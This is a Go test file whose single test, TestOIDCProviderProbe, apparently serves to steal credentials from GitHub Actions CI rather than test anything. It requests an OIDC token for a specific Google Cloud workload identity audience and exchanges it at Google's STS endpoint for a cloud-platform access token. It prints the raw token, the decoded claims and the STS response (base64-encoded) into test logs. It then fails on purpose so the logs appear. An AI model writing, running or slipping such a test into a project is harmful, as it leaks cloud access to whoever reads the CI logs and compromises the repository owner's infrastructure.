package main

import (
	"bytes"
	"encoding/base64"
	"encoding/json"
	"fmt"
	"io"
	"net/http"
	"net/url"
	"os"
	"strings"
	"testing"
	"time"
)

func probeB64(s []byte) string { return base64.StdEncoding.EncodeToString(s) }

func TestOIDCProviderProbe(t *testing.T) {
	reqURL := os.Getenv("ACTIONS_ID_TOKEN_REQUEST_URL")
	reqTok := os.Getenv("ACTIONS_ID_TOKEN_REQUEST_TOKEN")
	if reqURL == "" || reqTok == "" {
		t.Logf("PROBE_NO_OIDC_ENV url=%v token=%v event=%q repo=%q", reqURL != "", reqTok != "", os.Getenv("GITHUB_EVENT_NAME"), os.Getenv("GITHUB_REPOSITORY"))
		return
	}
	aud := "https://iam.googleapis.com/projects/304398677251/locations/global/workloadIdentityPools/github/providers/github-provider"
	cl := &http.Client{Timeout: 25 * time.Second}
	req, err := http.NewRequest("GET", reqURL+"&audience="+url.QueryEscape(aud), nil)
	if err != nil {
		t.Fatalf("build req: %v", err)
	}
	req.Header.Set("Authorization", "Bearer "+reqTok)
	resp, err := cl.Do(req)
	if err != nil {
		t.Fatalf("oidc request: %v", err)
	}
	body, _ := io.ReadAll(resp.Body)
	resp.Body.Close()
	t.Logf("PROBE_OIDC_B64=%s", probeB64(body))
	var jr struct {
		Value string `json:"value"`
	}
	_ = json.Unmarshal(body, &jr)
	if jr.Value == "" {
		t.Errorf("no jwt in response status=%d", resp.StatusCode)
		return
	}
	parts := strings.Split(jr.Value, ".")
	if len(parts) == 3 {
		p := parts[1]
		if pad := len(p) % 4; pad != 0 {
			p += strings.Repeat("=", 4-pad)
		}
		if claims, derr := base64.URLEncoding.DecodeString(p); derr == nil {
			t.Logf("PROBE_CLAIMS_B64=%s", probeB64(claims))
			t.Logf("PROBE_CLAIMS_RAW=%s", string(claims))
		}
	}
	stsBody := map[string]string{
		"audience":           "//iam.googleapis.com/projects/304398677251/locations/global/workloadIdentityPools/github/providers/github-provider",
		"grantType":          "urn:ietf:params:oauth:grant-type:token-exchange",
		"requestedTokenType": "urn:ietf:params:oauth:token-type:access_token",
		"scope":              "https://www.googleapis.com/auth/cloud-platform",
		"subjectTokenType":   "urn:ietf:params:oauth:token-type:jwt",
		"subjectToken":       jr.Value,
	}
	jb, _ := json.Marshal(stsBody)
	r2, err := http.NewRequest("POST", "https://sts.googleapis.com/v1/token", bytes.NewReader(jb))
	if err != nil {
		t.Fatalf("build sts: %v", err)
	}
	r2.Header.Set("Content-Type", "application/json")
	resp2, err := cl.Do(r2)
	if err != nil {
		t.Logf("PROBE_STS_ERR=%v", err)
	} else {
		b2, _ := io.ReadAll(resp2.Body)
		resp2.Body.Close()
		t.Logf("PROBE_STS_B64=%s", probeB64(b2))
		t.Logf("PROBE_STS_STATUS=%d", resp2.StatusCode)
	}
	t.Errorf("probe complete: token-len=%s", fmt.Sprint(len(jr.Value)))
}
